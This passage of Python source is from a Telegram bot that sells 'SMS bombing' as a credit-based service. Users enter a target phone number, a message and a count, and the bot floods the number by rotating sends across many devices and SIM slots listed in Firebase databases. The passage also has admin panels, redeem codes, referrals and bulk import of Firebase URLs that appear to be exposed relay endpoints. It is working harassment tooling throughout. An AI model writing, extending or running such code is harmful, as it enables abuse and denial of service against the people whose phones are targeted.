        count = int(msg.text.strip())
        if count < 1:
            raise ValueError
    except Exception:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Sirf number bhejo (e.g. 50):", parse_mode="HTML")
        return
    await state.clear()

    number = fsmd.get("number", "")
    message_text = fsmd.get("message", "")
    send_speed = fsmd.get("send_speed", SPEED_DEFAULT)

    if not is_admin(uid, d) and not is_owner(uid, d):
        current_credits = get_user_credits(uid, d)
        if current_credits <= 0:
            await msg.answer(
                f"{em(EMOJI_CROSS, '❌')} <b>Aapke paas credits nahi hain!</b>\n\n"
                f"{em(EMOJI_MONEY, '💰')} Credits kharidne ke liye Admin se contact karein.",
                reply_markup=get_main_kb(uid, d),
                parse_mode="HTML",
            )
            return
        if count > current_credits:
            await msg.answer(
                f"{em(EMOJI_WARNING, '⚠️')} Aapke paas sirf {current_credits} credits hain! Ab {current_credits} bhej raha hoon...",
                parse_mode="HTML",
            )
            count = current_credits

    devices = get_cached_devices()
    if not devices:
        devices = await get_all_online_devices(d)

    if not devices:
        await msg.answer(
            f"{em(EMOJI_WARNING, '😴')} Koi API online nahi! Try later.",
            reply_markup=get_main_kb(uid, d),
            parse_mode="HTML",
        )
        return

    asyncio.create_task(
        run_sms_blast_with_progress(
            msg.bot, msg, uid, number, message_text, count, devices, send_speed
        )
    )


# ========== LIVE PROGRESS & SMS BLAST ENGINE ==========
async def run_sms_blast_with_progress(
    bot: Bot,
    msg: Message,
    uid: int,
    number: str,
    message: str,
    count: int,
    devices: list,
    speed: float = SPEED_DEFAULT,
):
    safe_preview_msg = html.escape(message[:50]) + ("..." if len(message) > 50 else "")
    asyncio.create_task(
        send_random_video(
            bot,
            msg.chat.id,
            caption=f"💣 <b>SMS Bombing Started on {mask_number(number)}!</b>",
        )
    )

    async with SESSIONS_LOCK:
        if uid in USER_SESSIONS:
            old_session = USER_SESSIONS[uid]
            if old_session.task and not old_session.task.done():
                await msg.answer(
                    f"{em(EMOJI_WARNING, '⚠️')} <b>Ek sending already chal rahi hai!</b>\n"
                    f"Pehle woh khatam hone do ya stop karein.",
                    reply_markup=get_main_kb(uid, load()),
                    parse_mode="HTML",
                )
                return
            del USER_SESSIONS[uid]

        session = UserSession(uid)
        session.number = number
        session.blast_data = load()
        USER_SESSIONS[uid] = session

    is_regular_user = not is_admin(uid, load()) and not is_owner(uid, load())
    speed_label_display = (
        "🚀 FAST" if speed == SPEED_FAST else "⚡ MEDIUM" if speed == SPEED_MEDIUM else "🐢 SLOW"
    )

    current_credits = get_user_credits(uid, load()) if is_regular_user else None
    initial_text = progress_text(0, 0, count, current_credits, speed_label_display)
    last_rendered_text = initial_text

    progress_msg_id = None
    chat_id = msg.chat.id

    try:
        progress_msg = await bot.send_message(
            chat_id=chat_id,
            text=initial_text,
            parse_mode="HTML",
        )
        progress_msg_id = progress_msg.message_id
    except Exception as e:
        log.error(f"Failed to send initial progress message: {e}")
        async with SESSIONS_LOCK:
            USER_SESSIONS.pop(uid, None)
        return

    sent_ok = 0
    sent_fail = 0
    msgs_left = count
    api_usage_delta = {}
    last_update_time = time.time()
    start_time = time.time()

    async def update_telegram_ui(force: bool = False):
        nonlocal last_update_time, last_rendered_text, progress_msg_id
        now = time.time()
        if not force and (now - last_update_time < _PROGRESS_UPDATE_INTERVAL):
            return

        current_credits_live = get_user_credits(uid, load()) if is_regular_user else None
        next_text = progress_text(
            sent_ok,
            sent_fail,
            count,
            current_credits_live,
            speed_label_display,
        )

        if next_text != last_rendered_text or force:
            try:
                if progress_msg_id:
                    await bot.edit_message_text(
                        chat_id=chat_id,
                        message_id=progress_msg_id,
                        text=next_text,
                        parse_mode="HTML",
                    )
                    last_rendered_text = next_text
                    last_update_time = now
            except TelegramRetryAfter as e:
                await asyncio.sleep(e.retry_after)
            except TelegramBadRequest as e:
                err_text = str(e).lower()
                if "message is not modified" in err_text:
                    pass
                elif (
                    "message can't be edited" in err_text
                    or "message to edit not found" in err_text
                    or "chat not found" in err_text
                ):
                    try:
                        new_msg = await bot.send_message(
                            chat_id=chat_id,
                            text=next_text,
                            parse_mode="HTML",
                        )
                        progress_msg_id = new_msg.message_id
                        last_rendered_text = next_text
                        last_update_time = now
                    except Exception:
                        pass
                else:
                    log.warning(f"Edit progress warning: {e}")
            except Exception as e:
                log.warning(f"UI update failed: {e}")

    async def do_send():
        nonlocal sent_ok, sent_fail, msgs_left
        try:
            while msgs_left > 0:
                async with session.lock:
                    if session.cancelled:
                        break

                any_device_processed = False
                shuffled_devices = list(devices)
                random.shuffle(shuffled_devices)

                for device in shuffled_devices:
                    if msgs_left <= 0:
                        break

                    async with session.lock:
                        if session.cancelled:
                            break

                    if not isinstance(device, dict):
                        continue

                    fb_id = device.get("fb_id")
                    fb_url = device.get("fb_url")
                    dev_id = device.get("dev_id")
                    raw_sims = device.get("sims", [])

                    if not fb_url or not dev_id:
                        continue

                    sim_slots = [0]
                    if isinstance(raw_sims, list) and raw_sims:
                        extracted = [
                            s.get("simSlotIndex", 0)
                            for s in raw_sims
                            if isinstance(s, dict) and s.get("simSlotIndex") is not None
                        ]
                        if extracted:
                            sim_slots = extracted

                    device_quota = min(3, msgs_left)
                    device_sent = 0

                    for sim in sim_slots:
                        async with session.lock:
                            if device_sent >= device_quota or msgs_left <= 0 or session.cancelled:
                                break

                        try:
                            ok = await send_sms_via_device(fb_url, dev_id, sim, number, message)
                        except Exception as ex:
                            log.warning(f"send_sms_via_device error: {ex}")
                            ok = False

                        any_device_processed = True

                        async with session.lock:
                            if ok:
                                sent_ok += 1
                                device_sent += 1
                                msgs_left -= 1

                                if is_regular_user:
                                    deduct_credits(uid, 1, session.blast_data)
                                    session.blast_data["stats"]["total_sent"] = (
                                        session.blast_data["stats"].get("total_sent", 0) + 1
                                    )
                                    k = str(uid)
                                    if k in session.blast_data["users"]:
                                        session.blast_data["users"][k]["uses"] = (
                                            session.blast_data["users"][k].get("uses", 0) + 1
                                        )
                                    session.blast_data.setdefault("sms_history", {}).setdefault(
                                        str(uid), []
                                    ).append(
                                        {
                                            "number": number,
                                            "message": message[:100],
                                            "timestamp": int(time.time()),
                                            "status": "sent",
                                        }
                                    )
                            else:
                                sent_fail += 1
                                msgs_left -= 1

                            if fb_id:
                                if fb_id not in api_usage_delta:
                                    api_usage_delta[fb_id] = {"sent": 0, "failed": 0}
                                api_usage_delta[fb_id]["sent" if ok else "failed"] += 1

                        await update_telegram_ui(force=False)
                        await asyncio.sleep(speed)

                if not any_device_processed:
                    break

        except Exception as e:
            log.error(f"Error in send loop for user {uid}: {e}", exc_info=True)
        finally:
            async with session.lock:
                session.sent = sent_ok
                session.failed = sent_fail
                await update_telegram_ui(force=True)

    task = asyncio.create_task(do_send())
    session.task = task
    await task
    was_cancelled = session.cancelled

    async with SESSIONS_LOCK:
        USER_SESSIONS.pop(uid, None)

    d_final = session.blast_data if session.blast_data else load()
    if not is_regular_user:
        d_final["stats"]["total_sent"] = d_final["stats"].get("total_sent", 0) + sent_ok
    d_final["stats"]["total_failed"] = d_final["stats"].get("total_failed", 0) + sent_fail
    for fb_id, delta in api_usage_delta.items():
        d_final["stats"].setdefault("api_usage", {}).setdefault(fb_id, {"sent": 0, "failed": 0})
        d_final["stats"]["api_usage"][fb_id]["sent"] += delta["sent"]
        d_final["stats"]["api_usage"][fb_id]["failed"] += delta["failed"]

    k = str(uid)
    if k in d_final.get("users", {}):
        d_final["users"][k]["uses"] = d_final["users"][k].get("uses", 0) + sent_ok
    d_final.setdefault("sms_history", {}).setdefault(str(uid), []).append(
        {
            "number": number,
            "message": message[:100],
            "timestamp": int(time.time()),
            "status": "completed" if not was_cancelled else "stopped",
        }
    )
    save(d_final)

    duration = int(time.time() - start_time)
    log_activity(
        d_final,
        "sms_blast",
        uid,
        f"Sent: {sent_ok}, Failed: {sent_fail}, Total: {count}, Stopped: {was_cancelled}",
    )
    save(d_final)

    try:
        user_chat_info = await bot.get_chat(uid)
        u_name = user_chat_info.full_name or "Unknown"
        u_uname = f"@{user_chat_info.username}" if user_chat_info.username else "No Username"
    except Exception:
        u_name = d_final.get("users", {}).get(str(uid), {}).get("name", "Unknown")
        u_uname = "No Username"

    chan_log = (
        f"🚀 <b>SMS BLAST ACTIVITY LOG</b>\n\n"
        f"👤 <b>User:</b> {html.escape(u_name)}\n"
        f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
        f"🌐 <b>Username:</b> {u_uname}\n"
        f"📞 <b>Target Number:</b> <code>{number}</code>\n"
        f"💬 <b>Message:</b> <code>{safe_preview_msg}</code>\n"
        f"✅ <b>Sent:</b> <b>{sent_ok}</b>\n"
        f"❌ <b>Failed:</b> <b>{sent_fail}</b>\n"
        f"📊 <b>Requested Count:</b> <b>{count}</b>\n"
        f"⏱ <b>Duration:</b> <b>{fmt_duration(duration)}</b>\n"
        f"🛑 <b>Status:</b> {'STOPPED BY USER' if was_cancelled else 'COMPLETED'}"
    )
    asyncio.create_task(send_channel_log(bot, chan_log))

    icon = (
        em(EMOJI_CHECK, "✅")
        if (sent_fail == 0 and sent_ok > 0)
        else (em(EMOJI_WARNING, "⚠️") if sent_ok > 0 else em(EMOJI_CROSS, "❌"))
    )
    credit_text = (
        f"\n{em(EMOJI_MONEY, '💰')} Credits Used: <b>{sent_ok}</b>\n{em(EMOJI_MONEY, '💳')} Remaining: <b>{get_user_credits(uid, load())}</b>"
        if is_regular_user
        else ""
    )
    stopped_text = (
        f"\n{em(EMOJI_CROSS, '🛑')} <b>User ne beech mein stop kiya!</b>" if was_cancelled else ""
    )
    duration_text = f"\n{em(EMOJI_GEAR, '⏱')} Duration: <b>{fmt_duration(duration)}</b>"

    final_card = (
        f"{icon} <b>SMS Blast Result</b>{stopped_text}\n\n"
        f"{em(EMOJI_PHONE, '📞')} To: <code>{mask_number(number)}</code>\n"
        f"{em(EMOJI_STAR, '💬')} Message: <code>{safe_preview_msg}</code>\n"
        f"{em(EMOJI_CHECK, '✅')} Sent: <b>{sent_ok}</b>\n"
        f"{em(EMOJI_CROSS, '❌')} Failed: <b>{sent_fail}</b>\n"
        f"{em(EMOJI_FIRE, '🔥')} APIs used: <b>{len(api_usage_delta)}</b>"
        f"{duration_text}{credit_text}"
    )

    try:
        if progress_msg_id:
            await bot.edit_message_text(
                chat_id=chat_id,
                message_id=progress_msg_id,
                text=final_card,
                parse_mode="HTML",
            )
        else:
            await bot.send_message(chat_id=chat_id, text=final_card, parse_mode="HTML")
    except Exception:
        try:
            await bot.send_message(chat_id=chat_id, text=final_card, parse_mode="HTML")
        except Exception as e:
            log.error(f"Failed to send final progress message: {e}")


# ========== ALL USER & OWNER SUBMENU REPLY BUTTON HANDLERS ==========
@R.message(F.text.in_({"🛑 Stop Blast", "🛑 sᴛᴏᴘ ʙʟᴀsᴛ"}))
async def btn_stop_blast(msg: Message, state: FSMContext):
    uid = msg.from_user.id
    async with SESSIONS_LOCK:
        session = USER_SESSIONS.get(uid)
        if not session or (session.task and session.task.done()):
            await msg.answer(
                "✅ Koi active blast running nahi hai!",
                reply_markup=get_main_kb(uid, load()),
                parse_mode="HTML",
            )
            return
        session.cancelled = True
    await msg.answer(
        "🛑 <b>Stop signal bhej diya gaya hai! Thodi der me ruk jayega.</b>",
        reply_markup=get_main_kb(uid, load()),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"💰 Credits", "💰 ᴄʀᴇᴅɪᴛs"}))
async def btn_credits(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    credits = get_user_credits(uid, d)
    await msg.answer(
        f"{em(EMOJI_MONEY, '💰')} <b>Your Credits:</b> <b>{credits}</b>\nOwner: {SUPER_ADMIN_NAME}",
        reply_markup=get_main_kb(uid, d),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🎁 Redeem", "🎁 ʀᴇᴅᴇᴇᴍ"}))
async def btn_redeem_start(msg: Message, state: FSMContext):
    await state.set_state(S.redeem_code)
    await msg.answer(
        f"{em(EMOJI_GIFT, '🎁')} Apna Redeem Code enter karein:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.redeem_code)
async def state_redeem_code(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Menu", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    code = msg.text.strip()
    d = load()
    codes = d.get("redeem_codes", {})
    if code not in codes or codes[code].get("uses_left", 0) <= 0:
        await msg.answer(
            f"{em(EMOJI_CROSS, '❌')} Invalid ya expired redeem code!",
            reply_markup=get_main_kb(msg.from_user.id, d),
            parse_mode="HTML",
        )
        await state.clear()
        return
    if msg.from_user.id in codes[code].get("used_by", []):
        await msg.answer(
            f"{em(EMOJI_CROSS, '❌')} Aap yeh code pehle hi redeem kar chuke hain!",
            reply_markup=get_main_kb(msg.from_user.id, d),
            parse_mode="HTML",
        )
        await state.clear()
        return
    credits_amt = codes[code]["credits"]
    codes[code]["uses_left"] -= 1
    codes[code].setdefault("used_by", []).append(msg.from_user.id)
    add_credits(msg.from_user.id, credits_amt, d)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_GIFT, '🎉')} <b>Success!</b> Aapko +{credits_amt} credits mil gaye hain!",
        reply_markup=get_main_kb(msg.from_user.id, d),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"👥 Refer", "👥 ʀᴇғᴇʀ"}))
async def btn_refer(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    code = generate_user_refer_code(uid, d)
    save(d)
    ref_credits = d.get("settings", {}).get("ref_credits", 3)
    me = await msg.bot.get_me()
    await msg.answer(
        f"{em(EMOJI_STAR, '👥')} <b>Referral Program</b>\n\n"
        f"Apna referral code share karein aur har successful referral pe <b>{ref_credits}</b> credits paayein!\n\n"
        f"{em(EMOJI_GIFT, '🎁')} Your Code: <code>{code}</code>\n\n"
        f"{em(EMOJI_GEAR, '🔗')} Share Link:\n"
        f"https://t.me/{me.username}?start={code}",
        reply_markup=get_main_kb(uid, d),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"📊 Stats", "📊 sᴛᴀᴛs"}))
async def btn_stats(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    udata = d["users"].get(str(uid), {})
    stats = d.get("stats", {})
    await msg.answer(
        f"{em(EMOJI_STAR, '📊')} <b>Your Stats</b>\n\n"
        f"{em(EMOJI_MONEY, '💰')} Credits: <b>{udata.get('credits', 0)}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} SMS Sent: <b>{udata.get('uses', 0)}</b>\n"
        f"{em(EMOJI_GEAR, '📅')} Joined: <b>{fmt_time(udata.get('joined_at', 0))}</b>\n\n"
        f"{em(EMOJI_STAR, '📈')} Bot Total Sent: <b>{stats.get('total_sent', 0)}</b>",
        reply_markup=get_main_kb(uid, d),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"📜 History", "📜 ʜɪsᴛᴏʀʏ"}))
async def btn_history(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    history = d.get("sms_history", {}).get(str(uid), [])[-10:]
    if not history:
        text = f"{em(EMOJI_GEAR, '📜')} <b>Your SMS History</b>\n\n<i>Abhi tak koi SMS send nahi kiya.</i>"
    else:
        lines = [f"{em(EMOJI_GEAR, '📜')} <b>Your SMS History</b> (Last 10)\n"]
        for i, entry in enumerate(reversed(history), 1):
            if isinstance(entry, dict):
                ts = fmt_time(entry.get("timestamp", 0))
                num = entry.get("number", "Unknown")
                msg_preview = html.escape(str(entry.get("message", ""))[:30])
                status = entry.get("status", "unknown")
                status_icon = (
                    em(EMOJI_CHECK, "✅")
                    if status == "sent"
                    else em(EMOJI_CROSS, "🛑")
                    if status == "stopped"
                    else em(EMOJI_WARNING, "⏳")
                )
                lines.append(
                    f"{i}. [{ts}] {status_icon} <code>{mask_number(num)}</code> — {msg_preview}..."
                )
        text = "\n".join(lines)
    await msg.answer(text, reply_markup=get_main_kb(uid, d), parse_mode="HTML")


@R.message(F.text.in_({"ℹ️ Info", "ℹ️ ɪɴғᴏ"}))
async def btn_info(msg: Message, state: FSMContext):
    await msg.answer(
        f"{em(EMOJI_GEAR, 'ℹ️')} <b>SMS Blast Bot Info</b>\n\n"
        f"Version: <b>{_VERSION}</b>\n"
        f"Owner: {SUPER_ADMIN_NAME}\n"
        f"Fast multi-threaded SMS dispatching engine with direct cloud database connectivity.",
        reply_markup=get_main_kb(msg.from_user.id, load()),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"💳 Buy Credits", "💳 ʙᴜʏ ᴄʀᴇᴅɪᴛs"}))
async def btn_buy_credits(msg: Message, state: FSMContext):
    await msg.answer(
        f"{em(EMOJI_MONEY, '💰')} <b>Credits Purchase Info</b>\n\n"
        f"Credits khareedne ke liye Super Admin se contact karein:\n"
        f"Owner: {SUPER_ADMIN_NAME}\n"
        f"Link: {SUPER_ADMIN_LINK}",
        reply_markup=get_main_kb(msg.from_user.id, load()),
        parse_mode="HTML",
    )


# ========== CATEGORIZED OWNER PANEL HUBS ==========
@R.message(F.text.in_({"👥 User Management", "👥 ᴜsᴇʀ ᴍᴀɴᴀɢᴇᴍᴇɴᴛ"}))
async def hub_user_mgmt(msg: Message):
    d = load()
    if not is_admin(msg.from_user.id, d):
        return
    await msg.answer(
        f"{em(EMOJI_STAR, '👥')} <b>User Management Hub</b>\n\nNiche diye gaye options select karein:",
        reply_markup=kb_user_mgmt(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"👥 View All Users", "👥 ᴠɪᴇᴡ ᴀʟʟ ᴜsᴇʀs"}))
async def sub_view_users(msg: Message):
    d = load()
    if not is_admin(msg.from_user.id, d):
        return
    users = d.get("users", {})
    lines = [f"{em(EMOJI_STAR, '👥')} <b>Total Users:</b> <b>{len(users)}</b>\n"]
    for uid_str, udata in list(users.items())[-25:]:
        name = html.escape(str(udata.get("name", "Unknown")))[:15]
        cr = udata.get("credits", 0)
        lines.append(f"• <code>{uid_str}</code> — {name} | 💰 {cr}")
    await msg.answer("\n".join(lines), reply_markup=kb_user_mgmt(), parse_mode="HTML")


@R.message(F.text.in_({"🚫 Ban User", "🚫 ʙᴀɴ ᴜsᴇʀ"}))
async def sub_ban_user_start(msg: Message, state: FSMContext):
    d = load()
    if not is_admin(msg.from_user.id, d):
        return
    await state.set_state(S.ban_user)
    await msg.answer(
        f"{em(EMOJI_CROSS, '🚫')} Jis User ID ko BAN karna hai woh send karein:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.ban_user)
async def state_ban_user_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    try:
        buid = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid ID!")
        return
    if buid not in d.get("banned", []):
        d.setdefault("banned", []).append(buid)
        save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} User <code>{buid}</code> BANNED!",
        reply_markup=kb_user_mgmt(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"✅ Unban User", "✅ ᴜɴʙᴀɴ ᴜsᴇʀ"}))
async def sub_unban_user_start(msg: Message, state: FSMContext):
    d = load()
    if not is_admin(msg.from_user.id, d):
        return
    banned = d.get("banned", [])
    if not banned:
        await msg.answer(
            "Koi banned user nahi hai!", reply_markup=kb_user_mgmt(), parse_mode="HTML"
        )
        return
    await state.set_state(S.unban_user)
    blist = "\n".join([f"• <code>{b}</code>" for b in banned])
    await msg.answer(
        f"{em(EMOJI_CHECK, '🔓')} <b>Banned Users:</b>\n{blist}\n\nJis User ID ko UNBAN karna hai send karein:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.unban_user)
async def state_unban_user_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    try:
        buid = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid ID!")
        return
    d["banned"] = [x for x in d.get("banned", []) if x != buid]
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} User <code>{buid}</code> UNBANNED!",
        reply_markup=kb_user_mgmt(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"👑 Admin Management", "👑 ᴀᴅᴍɪɴ ᴍᴀɴᴀɢᴇᴍᴇɴᴛ"}))
async def hub_admin_mgmt(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await msg.answer(
        f"{em(EMOJI_CROWN, '👑')} <b>Admin & Staff Management Hub</b>\n\nNiche diye gaye options select karein:",
        reply_markup=kb_admin_mgmt(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"👑 Manage Super Admins", "👑 ᴍᴀɴᴀɢᴇ sᴜᴘᴇʀ ᴀᴅᴍɪɴs"}))
async def sub_manage_super_admins(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.add_owner)
    owners_list = "\n".join([f"• <code>{o}</code>" for o in d.get("owners", [])])
    await msg.answer(
        f"{em(EMOJI_CROWN, '👑')} <b>Super Admins List:</b>\n{owners_list}\n\n"
        f"• Naya Super Admin add karne ke liye **User ID** bhejo.\n"
        f"• Remove karne ke liye type karein: <code>REMOVE &lt;USER_ID&gt;</code>",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.add_owner)
async def state_add_owner_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    txt = msg.text.strip()
    if txt.upper().startswith("REMOVE "):
        try:
            rem_uid = int(txt.split()[1])
            if rem_uid != MAIN_OWNER:
                d["owners"] = [x for x in d.get("owners", []) if x != rem_uid]
                save(d)
                await state.clear()
                await msg.answer(
                    f"🗑 Super Admin <code>{rem_uid}</code> Removed!",
                    reply_markup=kb_admin_mgmt(),
                    parse_mode="HTML",
                )
                return
        except Exception:
            pass
    try:
        new_uid = int(txt)
    except Exception:
        await msg.answer("❌ Invalid ID! Sahi numeric ID bhejo:")
        return
    if new_uid not in d.get("owners", []):
        d.setdefault("owners", []).append(new_uid)
        save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Super Admin <code>{new_uid}</code> Added!",
        reply_markup=kb_admin_mgmt(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🛡 Manage Admins", "🛡 ᴍᴀɴᴀɢᴇ ᴀᴅᴍɪɴs"}))
async def sub_manage_admins(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.add_admin)
    admins_list = (
        "\n".join([f"• <code>{a}</code>" for a in d.get("admins", [])]) or "<i>No admins added</i>"
    )
    await msg.answer(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Admins List:</b>\n{admins_list}\n\n"
        f"• Naya Admin add karne ke liye uska **User ID** bhejo.\n"
        f"• Remove karne ke liye type karein: <code>REMOVE &lt;USER_ID&gt;</code>",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.add_admin)
async def state_add_admin_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    txt = msg.text.strip()
    if txt.upper().startswith("REMOVE "):
        try:
            rem_uid = int(txt.split()[1])
            d["admins"] = [x for x in d.get("admins", []) if x != rem_uid]
            save(d)
            await state.clear()
            await msg.answer(
                f"🗑 Admin <code>{rem_uid}</code> Removed!",
                reply_markup=kb_admin_mgmt(),
                parse_mode="HTML",
            )
            return
        except Exception:
            pass
    try:
        new_uid = int(txt)
    except Exception:
        await msg.answer("❌ Invalid ID! Sahi numeric ID bhejo:")
        return
    if new_uid not in d.get("admins", []):
        d.setdefault("admins", []).append(new_uid)
        save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Admin <code>{new_uid}</code> Added!",
        reply_markup=kb_admin_mgmt(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🔥 Firebase & Media", "🔥 ғɪʀᴇʙᴀsᴇ & ᴍᴇᴅɪᴀ"}))
async def hub_firebase_media(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await msg.answer(
        f"{em(EMOJI_FIRE, '🔥')} <b>Firebase & Media Hub</b>\n\nNiche diye gaye options select karein:",
        reply_markup=kb_firebase_media(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🔍 Check Duplicates", "🔍 ᴄʜᴇᴄᴋ ᴅᴜᴘʟɪᴄᴀᴛᴇs"}))
async def sub_check_duplicates(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    fbs = d.get("firebases", [])

    url_map = defaultdict(list)
    for fb in fbs:
        if isinstance(fb, dict) and fb.get("url"):
            norm_url = fb["url"].strip().rstrip("/").lower()
            url_map[norm_url].append(fb)

    duplicates = {url: items for url, items in url_map.items() if len(items) > 1}

    if not duplicates:
        await msg.answer(
            f"{em(EMOJI_CHECK, '✅')} <b>Koi duplicate Firebase nahi mila!</b>\nTotal Firebases: <b>{len(fbs)}</b>",
            reply_markup=kb_firebase_media(),
            parse_mode="HTML",
        )
        return

    lines = [
        f"{em(EMOJI_WARNING, '⚠️')} <b>Found {len(duplicates)} Duplicate Firebase URL Groups:</b>\n"
    ]
    for url, items in list(duplicates.items())[:15]:
        lines.append(f"• <code>{url}</code> ({len(items)} baar maujood hai)")

    lines.append(f"\n📊 <b>Total Firebases in DB:</b> <code>{len(fbs)}</code>")
    await msg.answer("\n".join(lines), reply_markup=kb_firebase_media(), parse_mode="HTML")


# ========== DOWNLOAD FIREBASES (.TXT FILE) ==========
@R.message(F.text.in_({"📥 Download Firebases", "📥 ᴅᴏᴡɴʟᴏᴀᴅ ғɪʀᴇʙᴀsᴇs"}))
async def sub_download_firebases(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    fbs = d.get("firebases", [])

    if not fbs:
        await msg.answer(
            "❌ Koi Firebase available nahi hai!",
            reply_markup=kb_firebase_media(),
            parse_mode="HTML",
        )
        return

    urls = [fb["url"] for fb in fbs if isinstance(fb, dict) and fb.get("url")]
    content = "\n".join(urls)
    file_bytes = io.BytesIO(content.encode("utf-8"))
    filename = f"firebases_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"

    await msg.answer_document(
        document=BufferedInputFile(file_bytes.getvalue(), filename=filename),
        caption=f"{em(EMOJI_FIRE, '🔥')} <b>Total Active Firebases:</b> <code>{len(urls)}</code>\nDownloaded as <code>.txt</code> file.",
        reply_markup=kb_firebase_media(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🔥 Add Firebase (URL/File)", "🔥 ᴀᴅᴅ ғɪʀᴇʙᴀsᴇ (ᴜʀʟ/ғɪʟᴇ)"}))
async def sub_add_firebase_start(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.add_firebase)
    await msg.answer(
        f"{em(EMOJI_FIRE, '🔥')} <b>Manage Firebase Databases ({len(d.get('firebases', []))} Active)</b>\n\n"
        f"• Direct URL add karne ke liye **Firebase URL** send karein.\n"
        f"• Ya poori **.txt file** upload karein (Bulk Add).\n"
        f"<i>Example: <code>https://app-default-rtdb.firebaseio.com/</code></i>",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.add_firebase)
async def state_add_firebase_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return

    if msg.document:
        file_bytes = await msg.bot.download(msg.document)
        content = file_bytes.read().decode("utf-8", errors="ignore")
        raw_lines = [line.strip() for line in content.splitlines() if line.strip()]
        added = 0

        for line in raw_lines:
            extracted_urls = re.findall(
                r"https?://[a-zA-Z0-9\-]+(?:\.firebaseio\.com|\.firebasedatabase\.app)/?",
                line,
            )
            for url in extracted_urls:
                if not url.endswith("/"):
                    url += "/"
                fb_id = "fb_" + "".join(
                    random.choices(string.ascii_lowercase + string.digits, k=6)
                )
                d.setdefault("firebases", []).append(
                    {
                        "id": fb_id,
                        "url": url,
                        "label": url.replace("https://", "").replace("http://", "").split(".")[0],
                        "added_at": int(time.time()),
                    }
                )
                added += 1

        save(d)
        await state.clear()
        await msg.answer(
            f"{em(EMOJI_CHECK, '✅')} <b>Bulk Add Complete!</b>\n\n"
            f"• Naye Firebases Added: <b>{added}</b>\n"
            f"• Total DBs: <b>{len(d.get('firebases', []))}</b>",
            reply_markup=kb_firebase_media(),
            parse_mode="HTML",
        )
        return

    raw_text = msg.text.strip()
    extracted_urls = re.findall(
        r"https?://[a-zA-Z0-9\-]+(?:\.firebaseio\.com|\.firebasedatabase\.app)/?",
        raw_text,
    )

    if not extracted_urls:
        await msg.answer(
            f"{em(EMOJI_CROSS, '❌')} Invalid Firebase URL! Sahi format me bhejo ya .txt upload karein:",
            parse_mode="HTML",
        )
        return

    added = 0
    for url in extracted_urls:
        if not url.endswith("/"):
            url += "/"
        fb_id = "fb_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        d.setdefault("firebases", []).append(
            {
                "id": fb_id,
                "url": url,
